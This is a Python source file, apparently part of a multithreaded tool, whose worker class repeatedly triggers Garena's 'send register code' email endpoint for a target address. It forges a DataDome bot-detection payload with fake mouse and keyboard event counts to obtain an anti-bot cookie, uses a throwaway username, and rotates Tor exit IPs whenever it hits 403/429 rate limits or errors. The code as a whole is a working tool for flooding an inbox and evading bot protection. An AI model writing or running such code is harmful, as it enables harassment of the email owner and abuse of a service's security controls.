import threading
import time
import warnings

import requests

from .tor_ctl import tor_ctl

warnings.filterwarnings('ignore')


class PPWorker:
    DD_URL = 'https://datadome.garena.com/js/'
    SSO_URL = 'https://sso.garena.com/api/send_register_code_email'

    UA = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36'

    BASE_HEADERS = {
        'Accept': 'application/json, text/plain, */*',
        'Content-Type': 'application/x-www-form-urlencoded;charset=utf-8',
        'User-Agent': UA,
        'Referer': 'https://sso.garena.com/universal/register?locale=en-US',
        'Origin': 'https://sso.garena.com',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate, br',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
        'Connection': 'close',
    }

    DD_HEADERS = {
        'User-Agent': UA,
        'Content-Type': 'application/x-www-form-urlencoded',
        'Referer': 'https://sso.garena.com/universal/register?locale=en-SG',
        'Connection': 'close',
    }

    DD_PAYLOAD = {
        'jsType': 'le',
        'eventCounters': '{"mousemove":1,"click":1,"keydown":11}',
        'ddk': 'AE3F04AD3F0D3A462481A337485081',
        'Referer': 'https://sso.garena.com/universal/register?locale=en-SG',
        'request': '/universal/register?locale=en-SG',
        'responsePage': 'origin',
        'ddv': '5.7.0',
    }

    def __init__(self, email, tid, use_tor, stop_event, stats, lock, hits, rate_limit=0.1):
        self.email = email
        self.tid = tid
        self.use_tor = use_tor
        self.stop_event = stop_event
        self.stats = stats
        self.lock = lock
        self.hits = hits
        self.rate_limit = rate_limit

        self._last_req = 0.0
        self._req_lock = threading.Lock()

    def _wait_rate(self):
        with self._req_lock:
            now = time.time()
            gap = now - self._last_req
            if gap < self.rate_limit:
                time.sleep(self.rate_limit - gap)
            self._last_req = time.time()

    def _session(self):
        s = requests.Session()
        if self.use_tor:
            s.proxies = tor_ctl.proxy_dict()
        s.verify = False
        s.timeout = 10
        return s

    def _get_datadome(self, session):
        try:
            r = session.post(
                self.DD_URL,
                headers=self.DD_HEADERS,
                data=self.DD_PAYLOAD,
                timeout=15,
            )
            result = r.json()
            if result.get('status') == 200:
                cookie_string = result.get('cookie', '')
                for part in cookie_string.split(';'):
                    if 'datadome=' in part:
                        return part.replace('datadome=', '').strip()
            return None
        except Exception:
            return None

    def run_once(self):
        if self.stop_event.is_set():
            return

        self._wait_rate()

        if self.use_tor and self.tid % 2 == 0:
            try:
                tor_ctl.rotate_ip()
            except Exception:
                pass

        session = self._session()
        try:
            token = self._get_datadome(session)
            if not token:
                with self.lock:
                    self.stats['sent'] += 1
                    self.stats['fail'] += 1
                return

            headers = self.BASE_HEADERS.copy()
            headers['Cookie'] = f'datadome={token}'

            payload = {
                'username': 'VaixSsootpx',
                'email': self.email,
                'locale': 'en-US',
                'format': 'json',
                'id': str(int(time.time() * 1000)),
            }

            r = session.post(self.SSO_URL, data=payload, headers=headers, timeout=10)

            with self.lock:
                self.stats['sent'] += 1

            if r.status_code == 200:
                try:
                    j = r.json()
                    if j.get('status') == 'ok':
                        with self.lock:
                            self.stats['ok'] += 1
                            self.hits.append({
                                'mode': 'PP',
                                'email': self.email,
                                'status': 200,
                                'ts': time.time(),
                            })
                    else:
                        with self.lock:
                            self.stats['fail'] += 1
                except Exception:
                    with self.lock:
                        self.stats['fail'] += 1

            elif r.status_code in (403, 429):
                if self.use_tor:
                    try:
                        tor_ctl.rotate_ip()
                    except Exception:
                        pass
                with self.lock:
                    self.stats['fail'] += 1
            else:
                with self.lock:
                    self.stats['fail'] += 1

        except Exception:
            if self.use_tor:
                try:
                    tor_ctl.rotate_ip()
                except Exception:
                    pass
            with self.lock:
                self.stats['fail'] += 1

        finally:
            try:
                session.close()
            except Exception:
                pass
